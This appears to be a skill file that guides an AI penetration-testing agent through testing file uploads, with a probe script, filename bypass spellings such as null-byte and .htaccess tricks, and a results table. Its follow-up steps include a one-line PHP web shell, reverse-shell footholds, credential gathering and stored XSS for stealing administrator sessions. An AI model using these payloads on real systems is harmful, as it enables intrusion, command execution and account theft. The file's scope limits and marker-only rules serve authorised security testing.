---
name: web-upload
description: Test file upload handling. Use when a form or API accepts files (profile pictures, attachments, imports, backups, avatars, documents). Uploads executable extensions and filename bypass spellings, fetches them back and reports whether the server executes them, stores them as active content or stores them raw, then drives the next step (web shell, stored XSS, configuration chain).
---

# File Upload Testing

The question is never "can I upload" but "what does the server do with the file afterwards". `upload_probe.py` uploads a marked file under many names and content types, locates the stored copy and fetches it: the marker without its code tag means the server executed the file.

## Before you run

1. The target must be inside the task scope; upload only files whose content is the marker (no real malware), and remove test files when the application offers a delete function.
2. Find the form: field name (`file`, `upload`, `avatar`, `image`, `attachment`, `import`, `backup`), CSRF token (a hidden form field or header taken from the page or the traffic capture), required extra fields (`folder`, `type`, `category`), and the session (`Cookie` or `Authorization` header from `web-auth`).
3. TLS certificates are not verified by default; add `--verify` to enforce them.

## 1. Upload

```bash
python3 ${SKILL_DIR}/scripts/upload_probe.py --url "https://host.example.com/upload" --field file --header "Cookie: session=$SESSION"
python3 ${SKILL_DIR}/scripts/upload_probe.py --url "https://host.example.com/api/media" --header "Authorization: Bearer $TOKEN" --extra "folder=avatars" --verify-format "https://cdn.host.example.com/media/{name}"
python3 ${SKILL_DIR}/scripts/upload_probe.py --url "https://host.example.com/upload" --extensions jsp,war,jspx --variant-ext jsp --variants double,upper,null-encoded --content-types image/png
```

| Option | Meaning |
|---|---|
| `--url`, `--field` | endpoint and the multipart field that carries the file |
| `--extensions` | extensions uploaded with their plain name (default php, php5, phtml, phar, jsp, aspx, svg, html, shtml, htaccess, txt); `txt` is the control |
| `--variant-ext`, `--variants` | extension used for the bypass spellings and which spellings: `double` (`x.php.jpg`), `trailing-dot`, `upper` (`x.PHP`), `mixed` (`x.pHP`), `space` (`x.php .jpg`), `semicolon` (`x.php;.jpg`), `ads` (`x.php::$DATA`), `null-raw`, `null-encoded` (`x.php%00.jpg`) |
| `--content-types` | content types tried with the plain variant name (image types get a `GIF89a` header in front of the code) |
| `--extra NAME=VALUE`, `--header 'Name: value'` | extra form fields and request headers (session, CSRF) |
| `--verify-format` | where uploads are served: `{name}` is the sent filename, `{stem}`, `{ext}`, `{path}` the path the server reported; without it the script uses the reported path or the upload URL plus the filename |
| `--verify-header` | headers for the fetch (session) |
| `--skip-chain` | skip the `.htaccess` follow-up |

File content follows the extension: PHP echoes the marker, JSP and ASP print it, SVG and HTML carry a script, SHTML an `exec` directive, `.htaccess` maps `.uploadprobe` to PHP.

Verdicts after fetching: `executed` (marker present, code tag gone), `stored-raw` (file served as uploaded: no execution by this handler), `stored-active` (HTML or SVG served with a scriptable content type: stored XSS), `stored`, `forbidden` (403), `not-retrieved`, `other-content` (another page: a login or the list view).

## 2. Read the result

| Result | Meaning | Next |
|---|---|---|
| `executed` | the server runs the extension | replace the marker with the command or web shell you need: `<?php system($_GET["c"]); ?>` for a small shell, a reverse shell payload when the task wants a foothold; the URL of the uploaded file is in the output |
| `stored-raw` for php | stored but not executed here | check where else the directory is reachable (another vhost, a CDN origin, a backup path); try the server's other handler spellings (`x.phtml`, `x.phar`, `.htaccess` chain) |
| `stored-active` | stored XSS | craft the SVG or HTML for the real payload (session theft, CSRF token capture), share the URL as the attack link |
| `htaccess-chain` executed | upload `.htaccess` then any extension executes | same as `executed` |
| `stored` for `double`, `trailing-dot`, `semicolon`, `ads` | the server keeps unusual names | try these spellings with real extensions when the plain name is rejected |
| everything `not-retrieved` | the upload is stored elsewhere or renamed | read the response snippet for the stored path, then pass `--verify-format` |
| upload 403 or 415 | extension or type validation | `null-encoded`, `double`, `space`, a different `--content-type`, a file name without extension plus a `Content-Type` the server copies |

## 3. Chains

- **Web shell to command execution**: once `executed`, the shell gives the same primitives as `web-inject` (command output, file reads); continue with the same progression (`id`, configuration, credentials).
- **Stored XSS**: the uploaded HTML or SVG is served from the application origin; use it against an administrator (preview pages, file list pages) when the engagement includes social engineering.
- **Archive and import features**: ZIP imports with path traversal (`../../` entries), XXE in XML or DOCX imports, deserialization in Java serialized uploads: the `traversal` test shows whether relative names are kept.
- **Backup and restore**: an uploaded backup that is later restored can carry users or configuration: read the restore feature before using it.

## Write back

- `report_finding`: `vulnclass` `Unrestricted File Upload` (`severity` critical when `executed`, high when stored raw under an executable name or when `.htaccess` can be uploaded, medium for stored active content); `summary` with endpoint, the filename and content type that passed; `evidence` = the upload response, the fetch response showing the executed marker or raw tag, the URL; `traffic_refs` for the upload and the fetch; `intent_id`.
- `record_fact`: blocked extensions and types, the naming scheme of stored files, where uploads are served.
- `record_intelligence`: the URL of a working shell or active file (for later intents).
- `insert_assets`: the upload endpoint and the serving path as `endpoint` assets.

## Rules

- Upload only marker files; the content is fixed by the script and contains nothing beyond the marker.
- Keep the number of uploads reasonable: the default matrix is about 30 requests; narrow `--extensions`, `--variants` and `--content-types` to what the technology stack makes plausible.
- Remove test files when the application offers a delete function for them.
